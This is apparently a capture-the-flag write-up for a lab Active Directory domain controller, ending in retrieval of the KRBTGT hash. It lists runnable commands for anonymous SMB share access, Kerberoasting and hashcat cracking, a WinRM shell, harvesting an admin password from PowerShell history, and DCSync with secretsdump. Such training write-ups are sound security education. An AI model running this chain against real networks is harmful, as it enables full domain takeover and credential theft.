# MartiniAD Writeup

**Difficulty:** Easy
**Target:** 10.1.124.245 (DC01, domain DRY.MARTINI.BARS)
**Objective:** Retrieve the KRBTGT NT hash from the domain controller.

---

## Recon

### Port Scan

The host is a Windows Server 2025 domain controller. Relevant open ports:

    53/tcp    domain          Simple DNS Plus
    88/tcp    kerberos-sec    Microsoft Windows Kerberos
    135/tcp   msrpc
    139/tcp   netbios-ssn
    389/tcp   ldap            Domain: DRY.MARTINI.BARS
    445/tcp   microsoft-ds
    464/tcp   kpasswd5
    593/tcp   ncacn_http
    636/tcp   ldapssl
    3268/tcp  globalcatLDAP
    3269/tcp  globalcatLDAPssl
    3389/tcp  ms-wbt-server   RDP, NTLM info reveals DC01.DRY.MARTINI.BARS
    5985/tcp  wsman           WinRM
    9389/tcp  adws

SMB signing is not required and LDAP signing is enforced. Kerberos needs the DC's FQDN and a clock within five minutes of the DC, so the hosts file was updated and the time was checked with `ntpdate`.

### Null Session and Share Enumeration

Anonymous SMB access is allowed:

    nxc smb 10.1.124.245 -u '' -p '' --shares

The `notes` share is readable without credentials and is not a default share.

---

## Credential Exposure in the notes Share
![alt text](image-2.png)

Pulling the share with an anonymous session retrieved `notes.txt`:

    smbclient //10.1.124.245/notes -N -c 'recurse ON; prompt OFF; mget *'
    cat notes.txt

The file contained a username and password for `mprice`. The raw bytes showed the password was `*martini*` (the trailing `%` in the displayed text was not part of it, confirmed with `cat -A` and `xxd`).

    LDAP  [+] DRY.MARTINI.BARS\mprice:*martini*

---

## LDAP User Enumeration

With the `mprice` credential, the user list was retrieved over LDAP. SMB authentication kept timing out, so LDAP was used for authenticated enumeration:

    nxc ldap 10.1.124.245 -u mprice -p '*martini*' --users

Users found: Administrator, Guest, krbtgt, mprice, athena.t0, ATHENA_SVC.

`ATHENA_SVC` has a service principal name, and `athena.t0` is in Domain Admins, so both were of interest.
![alt text](image-3.png)
---

## Kerberoasting ATHENA_SVC

Requesting service tickets for SPN-bearing accounts returned a hash for `ATHENA_SVC`:

    impacket-GetUserSPNs DRY.MARTINI.BARS/mprice:'*martini*' -dc-ip 10.1.124.245 -request -outputfile kerberoast.txt

The account's SPN is `HTTP/athena.dry.martini.bar`, and the account is a member of Remote Management Users.

The hash was cracked offline with hashcat (mode 13100):

    hashcat -m 13100 kerberoast.txt --show
    ATHENA_SVC : 1dirtymartini

![alt text](image-4.png)

---

## WinRM Access as ATHENA_SVC

Because `ATHENA_SVC` is in Remote Management Users and WinRM (5985) is open, a shell was obtained:

    evil-winrm -i 10.1.124.245 -u ATHENA_SVC -p '1dirtymartini'

The account has no administrative privileges. The useful findings were in the file system and in PowerShell history.
![alt text](image-5.png)
---

## Plaintext Administrator Password in PowerShell History

Checking the account's PSReadLine history file:

    Get-Content C:\Users\ATHENA_SVC\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

The history contained a command that set the Administrator password in plaintext:

    net user administrator "ebz0yxy3txh9BDE*yeh"
![alt text](image-6.png)
Group membership showed Administrator and athena.t0 are both members of Domain Admins:

    net group "Domain Admins" /domain
    Members: Administrator, athena.t0

---

## DCSync as Administrator

Using the Administrator credential, the domain controller was queried for replication data, targeting only the krbtgt account:

    nxc smb 10.1.124.245 -u Administrator -p 'ebz0yxy3txh9BDE*yeh'
    impacket-secretsdump 'DRY.MARTINI.BARS/Administrator:ebz0yxy3txh9BDE*yeh'@10.1.124.245 -just-dc-user krbtgt


**KRBTGT NT hash: `[HASH]`**
![alt text](image-7.png)
---

## Summary of Access Chain

1. Anonymous SMB access exposed a readable `notes` share.
2. `notes.txt` contained the `mprice` credential.
3. LDAP enumeration listed the domain users.
4. `ATHENA_SVC` was Kerberoasted and its password cracked to `1dirtymartini`.
5. WinRM as `ATHENA_SVC` exposed PowerShell history with the Administrator password.
6. The Administrator account, a Domain Admin, was used to DCSync the KRBTGT hash.